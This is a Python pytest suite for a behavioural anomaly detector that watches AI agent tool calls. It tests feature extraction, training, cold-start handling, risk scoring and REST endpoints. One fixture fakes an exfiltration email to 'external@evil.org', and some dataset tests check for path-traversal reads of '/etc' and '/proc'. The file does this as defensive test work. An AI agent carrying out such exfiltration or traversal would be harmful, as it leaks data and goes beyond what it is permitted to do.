"""Tests for AgentGuard Phase 3.1 — Agent Behavioral DNA.

Covers:
- Feature extraction
- Synthetic dataset generation
- Model training and persistence
- Anomaly detection (normal, anomalous, cold-start)
- Risk engine integration
- REST API endpoints
- DB persistence of behavioral profiles
"""

import os
import uuid
import shutil
import tempfile
from typing import List, Dict, Any

import numpy as np
import pytest
from fastapi.testclient import TestClient

from app.main import app
from app.interceptor.models import ToolCallContext
from app.behavioral_profiler.models import AnomalySeverity, BehavioralAnomalyResult
from app.behavioral_profiler.features import FeatureExtractor, FEATURE_NAMES
from app.behavioral_profiler.dataset import (
    generate_normal_activity,
    generate_anomalous_activity,
)
from app.behavioral_profiler.trainer import ProfileTrainer
from app.behavioral_profiler.detector import BehavioralAnomalyDetector
from app.behavioral_profiler.profiler import AgentBehaviorProfiler

client = TestClient(app)


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------

@pytest.fixture(scope="module")
def tmp_model_dir():
    """Temporary directory for model persistence during tests."""
    d = tempfile.mkdtemp(prefix="agentguard_test_models_")
    yield d
    shutil.rmtree(d, ignore_errors=True)


@pytest.fixture(scope="module")
def normal_records() -> List[Dict[str, Any]]:
    return generate_normal_activity("test-agent", n_samples=50, seed=1)


@pytest.fixture(scope="module")
def anomalous_records() -> List[Dict[str, Any]]:
    return generate_anomalous_activity("test-agent", anomaly_type="off_hours_access", n_samples=5, seed=77)


@pytest.fixture(scope="module")
def trained_pair(tmp_model_dir, normal_records):
    """Train a model once and reuse across tests in the module."""
    trainer = ProfileTrainer(model_dir=tmp_model_dir)
    profile, model = trainer.train("module-agent", normal_records, save=True)
    return profile, model, trainer


@pytest.fixture()
def context_normal() -> ToolCallContext:
    return ToolCallContext(
        call_id=f"call-{uuid.uuid4().hex[:8]}",
        agent_id="test-agent",
        session_id="sess-normal",
        tool_name="search_emails",
        arguments={"query": "weekly report", "limit": 10},
        timestamp="2026-11-25T14:00:00+00:00",
    )


@pytest.fixture()
def context_anomalous() -> ToolCallContext:
    return ToolCallContext(
        call_id=f"call-{uuid.uuid4().hex[:8]}",
        agent_id="test-agent",
        session_id="sess-anomalous",
        tool_name="send_email",
        arguments={
            "to": "external@evil.org",
            "subject": "exfil",
            "body": "data chunk",
        },
    )


# ---------------------------------------------------------------------------
# 1. Feature Extraction Tests
# ---------------------------------------------------------------------------

class TestFeatureExtractor:

    def test_feature_names_stable(self):
        """FEATURE_NAMES must stay in canonical order."""
        assert len(FEATURE_NAMES) == 9
        assert "tool_encoded" in FEATURE_NAMES
        assert "hour_of_day" in FEATURE_NAMES
        assert "risk_score" in FEATURE_NAMES

    def test_extract_matrix_shape(self, normal_records):
        extractor = FeatureExtractor()
        X, names = extractor.extract_matrix(normal_records)
        assert X.shape == (len(normal_records), len(FEATURE_NAMES))
        assert names == FEATURE_NAMES

    def test_extract_empty_records(self):
        extractor = FeatureExtractor()
        X, names = extractor.extract_matrix([])
        assert X.shape[0] == 0
        assert names == FEATURE_NAMES

    def test_single_vector_shape(self, normal_records):
        extractor = FeatureExtractor()
        vec = extractor.extract_single_vector(normal_records[0])
        assert vec.shape == (len(FEATURE_NAMES),)
        assert vec.dtype == np.float64

    def test_tool_encoding_known_tools(self):
        extractor = FeatureExtractor()
        for tool, expected_idx in [("search_emails", 0), ("read_file", 1), ("send_email", 2)]:
            rec = {"tool_name": tool, "arguments": {}, "timestamp": None,
                   "decision": "ALLOW", "execution_duration_ms": 100, "risk_score": 10}
            vec = extractor.extract_single_vector(rec)
            assert int(vec[0]) == expected_idx, f"Expected {expected_idx} for {tool}, got {vec[0]}"

    def test_sensitive_path_flag(self):
        extractor = FeatureExtractor()
        rec = {"tool_name": "read_file", "arguments": {"path": "/data/exports/file.csv"},
               "timestamp": None, "decision": "ALLOW", "execution_duration_ms": 100, "risk_score": 10}
        vec = extractor.extract_single_vector(rec)
        assert vec[7] == 1.0, "has_sensitive_path should be 1 for /data/* paths"

    def test_non_sensitive_path(self):
        extractor = FeatureExtractor()
        rec = {"tool_name": "read_file", "arguments": {"path": "/tmp/file.txt"},
               "timestamp": None, "decision": "ALLOW", "execution_duration_ms": 100, "risk_score": 10}
        vec = extractor.extract_single_vector(rec)
        assert vec[7] == 0.0

    def test_tool_repetition_tracking(self, normal_records):
        extractor = FeatureExtractor()
        # Feed same tool twice in window
        recs = [{"tool_name": "read_file", "arguments": {}, "timestamp": None,
                 "decision": "ALLOW", "execution_duration_ms": 100, "risk_score": 0}] * 6
        X, _ = extractor.extract_matrix(recs)
        # Last row should have repetition > 0
        assert X[-1][8] > 0, "tool_repetition should count repeated tool calls"


# ---------------------------------------------------------------------------
# 2. Dataset Generation Tests
# ---------------------------------------------------------------------------

class TestDatasetGeneration:

    def test_normal_activity_count(self):
        recs = generate_normal_activity("agent-x", n_samples=30)
        assert len(recs) == 30

    def test_normal_activity_structure(self):
        recs = generate_normal_activity("agent-x", n_samples=5)
        for rec in recs:
            assert "tool_name" in rec
            assert "agent_id" in rec
            assert rec["decision"] == "ALLOW"
            assert rec["tool_name"] in ("search_emails", "read_file", "send_email")

    def test_normal_activity_reproducible(self):
        a = generate_normal_activity("agent-seed", n_samples=20, seed=42)
        b = generate_normal_activity("agent-seed", n_samples=20, seed=42)
        assert [r["tool_name"] for r in a] == [r["tool_name"] for r in b]

    def test_anomaly_excessive_calls(self):
        recs = generate_anomalous_activity("agent-x", "excessive_calls", n_samples=5)
        assert len(recs) == 5
        for rec in recs:
            assert rec["tool_name"] == "read_file"

    def test_anomaly_unusual_tool(self):
        recs = generate_anomalous_activity("agent-x", "unusual_tool", n_samples=5)
        assert all(r["tool_name"] == "send_email" for r in recs)

    def test_anomaly_path_traversal(self):
        recs = generate_anomalous_activity("agent-x", "path_traversal_attempt", n_samples=5)
        assert all(r["tool_name"] == "read_file" for r in recs)
        assert all(".." in r["arguments"]["path"] or "/proc" in r["arguments"]["path"]
                   or "/etc" in r["arguments"]["path"] for r in recs)

    def test_anomaly_off_hours(self):
        recs = generate_anomalous_activity("agent-x", "off_hours_access", n_samples=5)
        from datetime import datetime
        for rec in recs:
            ts = rec["timestamp"]
            dt = datetime.fromisoformat(ts.replace("Z", "+00:00"))
            assert 0 <= dt.hour <= 5, f"Expected off-hours (0-5), got {dt.hour}"


# ---------------------------------------------------------------------------
# 3. Model Training & Persistence Tests
# ---------------------------------------------------------------------------

class TestProfileTrainer:

    def test_train_produces_profile(self, normal_records, tmp_model_dir):
        trainer = ProfileTrainer(model_dir=tmp_model_dir)
        profile, model = trainer.train("train-agent-1", normal_records, save=False)
        assert profile.agent_id == "train-agent-1"
        assert profile.sample_count == len(normal_records)
        assert len(profile.feature_names) == len(FEATURE_NAMES)

    def test_train_saves_model_to_disk(self, normal_records, tmp_model_dir):
        trainer = ProfileTrainer(model_dir=tmp_model_dir)
        profile, _ = trainer.train("train-agent-2", normal_records, save=True)
        assert profile.model_path is not None
        assert os.path.exists(profile.model_path)

    def test_load_model_roundtrip(self, normal_records, tmp_model_dir):
        trainer = ProfileTrainer(model_dir=tmp_model_dir)
        trainer.train("train-agent-rt", normal_records, save=True)
        loaded = trainer.load_model("train-agent-rt")
        assert loaded is not None
        model, feat_names = loaded
        assert feat_names == FEATURE_NAMES

    def test_load_missing_agent_returns_none(self, tmp_model_dir):
        trainer = ProfileTrainer(model_dir=tmp_model_dir)
        result = trainer.load_model("agent-does-not-exist-xyz")
        assert result is None

    def test_train_requires_minimum_records(self, tmp_model_dir):
        trainer = ProfileTrainer(model_dir=tmp_model_dir)
        with pytest.raises(ValueError, match="at least 2 records"):
            trainer.train("bad-agent", [generate_normal_activity("x", 1)[0]], save=False)

    def test_model_exists_check(self, normal_records, tmp_model_dir):
        trainer = ProfileTrainer(model_dir=tmp_model_dir)
        trainer.train("model-exists-agent", normal_records, save=True)
        assert trainer.model_exists("model-exists-agent") is True
        assert trainer.model_exists("no-such-agent-xyz") is False

    def test_tool_distribution_sums_to_one(self, normal_records, tmp_model_dir):
        trainer = ProfileTrainer(model_dir=tmp_model_dir)
        profile, _ = trainer.train("dist-agent", normal_records, save=False)
        total = sum(profile.tool_distribution.values())
        assert abs(total - 1.0) < 0.001


# ---------------------------------------------------------------------------
# 4. Anomaly Detection Tests
# ---------------------------------------------------------------------------

class TestBehavioralAnomalyDetector:

    def test_normal_behavior_not_flagged(self, trained_pair, context_normal):
        profile, model, trainer = trained_pair
        # Temporarily set model dir to tmp
        detector = BehavioralAnomalyDetector()
        result = detector.detect(
            agent_id=profile.agent_id,
            context=context_normal,
            profile=profile,
        )
        # Normal call on trained agent should not be CRITICAL
        assert result.is_cold_start is False
        assert result.severity in (AnomalySeverity.LOW, AnomalySeverity.MEDIUM)

    def test_cold_start_no_profile(self, context_normal):
        """Agent with no profile → safe cold-start result."""
        detector = BehavioralAnomalyDetector()
        result = detector.detect(
            agent_id="brand-new-agent",
            context=context_normal,
            profile=None,
        )
        assert result.is_cold_start is True
        assert result.is_anomaly is False
        assert result.severity == AnomalySeverity.LOW
        assert result.normalized_score == 0

    def test_cold_start_insufficient_samples(self, context_normal):
        """Agent with less than min_training_samples → cold-start."""
        from app.behavioral_profiler.models import AgentBehavioralProfile
        thin_profile = AgentBehavioralProfile(
            agent_id="thin-agent",
            sample_count=3,  # Below min of 10
        )
        detector = BehavioralAnomalyDetector()
        result = detector.detect(
            agent_id="thin-agent",
            context=context_normal,
            profile=thin_profile,
        )
        assert result.is_cold_start is True

    def test_severity_classification(self):
        detector = BehavioralAnomalyDetector()
        assert detector._classify_severity(0, False) == AnomalySeverity.LOW
        assert detector._classify_severity(80, True) == AnomalySeverity.CRITICAL
        assert detector._classify_severity(60, True) == AnomalySeverity.HIGH
        assert detector._classify_severity(40, True) == AnomalySeverity.MEDIUM
        assert detector._classify_severity(20, True) == AnomalySeverity.LOW

    def test_findings_sorted_by_deviation(self, trained_pair, context_anomalous):
        profile, _, _ = trained_pair
        detector = BehavioralAnomalyDetector()
        result = detector.detect(
            agent_id=profile.agent_id,
            context=context_anomalous,
            profile=profile,
        )
        if result.findings and len(result.findings) > 1:
            for i in range(len(result.findings) - 1):
                assert result.findings[i].deviation_score >= result.findings[i + 1].deviation_score

    def test_anomaly_result_fields_present(self, trained_pair, context_normal):
        profile, _, _ = trained_pair
        detector = BehavioralAnomalyDetector()
        result = detector.detect(profile.agent_id, context_normal, profile)
        assert isinstance(result, BehavioralAnomalyResult)
        assert result.agent_id == profile.agent_id
        assert isinstance(result.anomaly_score, float)
        assert 0 <= result.normalized_score <= 100
        assert result.assessed_at is not None


# ---------------------------------------------------------------------------
# 5. Risk Engine Integration Tests
# ---------------------------------------------------------------------------

class TestRiskEngineIntegration:

    def test_behavioral_anomaly_category_in_risk_model(self):
        from app.risk_engine.models import RiskFactorCategory
        assert hasattr(RiskFactorCategory, "BEHAVIORAL_ANOMALY")
        assert RiskFactorCategory.BEHAVIORAL_ANOMALY.value == "behavioral_anomaly"

    def test_risk_engine_handles_cold_start_agent(self):
        """Cold-start agents should not raise errors in risk engine."""
        from app.risk_engine.engine import ContextualRiskEngine
        engine = ContextualRiskEngine()
        context = ToolCallContext(
            call_id="call-rsk-cold",
            agent_id="new-unseen-agent-" + uuid.uuid4().hex[:6],
            session_id="sess-rsk-cold",
            tool_name="search_emails",
            arguments={"query": "invoices"},
        )
        assessment = engine.assess(context)
        # Should not crash; cold-start adds 0 delta
        assert assessment.risk_score >= 0
        # Cold-start factor should be present
        behavioral_factors = [
            f for f in assessment.contributing_factors
            if f.category.value == "behavioral_anomaly"
        ]
        assert len(behavioral_factors) >= 1
        cold_start_factor = behavioral_factors[0]
        assert cold_start_factor.score_delta == 0

    def test_risk_engine_produces_assessment_without_error(self):
        from app.risk_engine.engine import ContextualRiskEngine
        engine = ContextualRiskEngine()
        context = ToolCallContext(
            call_id="call-rsk-normal",
            agent_id="agentguard-agent",
            session_id="sess-rsk-normal",
            tool_name="search_emails",
            arguments={"query": "reports"},
        )
        assessment = engine.assess(context)
        assert assessment is not None
        assert 0 <= assessment.risk_score <= 100


# ---------------------------------------------------------------------------
# 6. Profiler High-Level API Tests
# ---------------------------------------------------------------------------

class TestAgentBehaviorProfiler:

    def test_update_profile_insufficient_data(self):
        """Agent with no audit records stays cold-start."""
        profiler = AgentBehaviorProfiler()
        # Agent with no records in DB
        result = profiler.update_profile("agent-no-history-" + uuid.uuid4().hex[:6])
        assert result is None

    def test_get_profile_returns_none_for_unknown_agent(self):
        profiler = AgentBehaviorProfiler()
        profile = profiler.get_profile("completely-unknown-agent-" + uuid.uuid4().hex[:6])
        assert profile is None

    def test_get_profile_status_unknown_agent(self):
        profiler = AgentBehaviorProfiler()
        status = profiler.get_profile_status("unknown-status-agent-" + uuid.uuid4().hex[:6])
        assert status["has_profile"] is False
        assert status["is_cold_start"] is True

    def test_analyze_returns_result_for_cold_start_agent(self, context_normal):
        profiler = AgentBehaviorProfiler()
        result = profiler.analyze(
            agent_id="fresh-agent-" + uuid.uuid4().hex[:6],
            context=context_normal,
        )
        assert result.is_cold_start is True

    def test_list_profiles_returns_list(self):
        profiler = AgentBehaviorProfiler()
        profiles = profiler.list_profiles()
        assert isinstance(profiles, list)


# ---------------------------------------------------------------------------
# 7. Database Persistence Tests
# ---------------------------------------------------------------------------

class TestBehavioralProfilePersistence:

    def test_save_and_load_profile_roundtrip(self, normal_records, tmp_model_dir):
        """Train a profile, save to DB, reload from DB, verify integrity."""
        from app.policy.repository import get_repository
        from app.behavioral_profiler.models import AgentBehavioralProfile

        repo = get_repository()
        agent_id = "db-persist-agent-" + uuid.uuid4().hex[:6]

        profile = AgentBehavioralProfile(
            agent_id=agent_id,
            sample_count=50,
            tool_distribution={"search_emails": 0.5, "read_file": 0.35, "send_email": 0.15},
            avg_calls_per_session=5.0,
            feature_means={"tool_encoded": 0.65},
            feature_stds={"tool_encoded": 0.5},
            feature_names=FEATURE_NAMES,
            model_path="/tmp/test_model.pkl",
        )

        repo.save_behavioral_profile(profile)
        loaded = repo.get_behavioral_profile(agent_id)

        assert loaded is not None
        assert loaded.agent_id == agent_id
        assert loaded.sample_count == 50
        assert abs(loaded.avg_calls_per_session - 5.0) < 0.01
        assert loaded.tool_distribution == profile.tool_distribution
        assert loaded.feature_names == FEATURE_NAMES

    def test_list_behavioral_profiles_includes_saved(self):
        from app.policy.repository import get_repository
        from app.behavioral_profiler.models import AgentBehavioralProfile

        repo = get_repository()
        agent_id = "list-test-agent-" + uuid.uuid4().hex[:6]
        profile = AgentBehavioralProfile(
            agent_id=agent_id,
            sample_count=20,
        )
        repo.save_behavioral_profile(profile)
        all_profiles = repo.list_behavioral_profiles()
        agent_ids = [p["agent_id"] for p in all_profiles]
        assert agent_id in agent_ids

    def test_save_profile_overwrites_existing(self):
        from app.policy.repository import get_repository
        from app.behavioral_profiler.models import AgentBehavioralProfile

        repo = get_repository()
        agent_id = "overwrite-agent-" + uuid.uuid4().hex[:6]

        p1 = AgentBehavioralProfile(agent_id=agent_id, sample_count=10)
        repo.save_behavioral_profile(p1)

        p2 = AgentBehavioralProfile(agent_id=agent_id, sample_count=100)
        repo.save_behavioral_profile(p2)

        loaded = repo.get_behavioral_profile(agent_id)
        assert loaded.sample_count == 100


# ---------------------------------------------------------------------------
# 8. REST API Endpoint Tests
# ---------------------------------------------------------------------------

class TestBehavioralAPIEndpoints:

    def test_train_endpoint_cold_start(self):
        """Agent with no audit history returns cold_start status."""
        agent_id = "api-train-cold-" + uuid.uuid4().hex[:6]
        response = client.post(f"/agent/behavioral/train/{agent_id}")
        assert response.status_code == 200
        data = response.json()
        assert data["status"] == "cold_start"
        assert data["agent_id"] == agent_id

    def test_list_profiles_endpoint(self):
        response = client.get("/agent/behavioral/profiles")
        assert response.status_code == 200
        data = response.json()
        assert "profiles" in data
        assert "total" in data
        assert isinstance(data["profiles"], list)

    def test_get_profile_endpoint_unknown_agent(self):
        agent_id = "api-get-unknown-" + uuid.uuid4().hex[:6]
        response = client.get(f"/agent/behavioral/profiles/{agent_id}")
        assert response.status_code == 200
        data = response.json()
        assert data["status"]["has_profile"] is False
        assert data["profile"] is None

    def test_analyze_endpoint(self):
        payload = {
            "agent_id": "api-analyze-agent-" + uuid.uuid4().hex[:6],
            "tool_name": "search_emails",
            "arguments": {"query": "reports"},
        }
        response = client.post("/agent/behavioral/analyze", json=payload)
        assert response.status_code == 200
        data = response.json()
        assert "is_anomaly" in data
        assert "severity" in data
        assert "explanation" in data
        assert "normalized_score" in data
        assert 0 <= data["normalized_score"] <= 100

    def test_analyze_endpoint_cold_start(self):
        """Brand new agent → cold-start result."""
        payload = {
            "agent_id": "brand-new-" + uuid.uuid4().hex[:6],
            "tool_name": "read_file",
            "arguments": {"path": "/data/report.txt"},
        }
        response = client.post("/agent/behavioral/analyze", json=payload)
        assert response.status_code == 200
        data = response.json()
        assert data["is_cold_start"] is True
        assert data["is_anomaly"] is False

    def test_behavioral_config_endpoint(self):
        response = client.get("/agent/behavioral/config")
        assert response.status_code == 200
        data = response.json()
        assert "enabled" in data
        assert "min_training_samples" in data
        assert "anomaly_threshold" in data
        assert "contamination" in data
        assert "risk_score_weight" in data

    def test_health_check_includes_behavioral_fields(self):
        response = client.get("/health")
        assert response.status_code == 200
        data = response.json()
        assert "behavioral_profiling_active" in data
        assert "behavioral_min_training_samples" in data
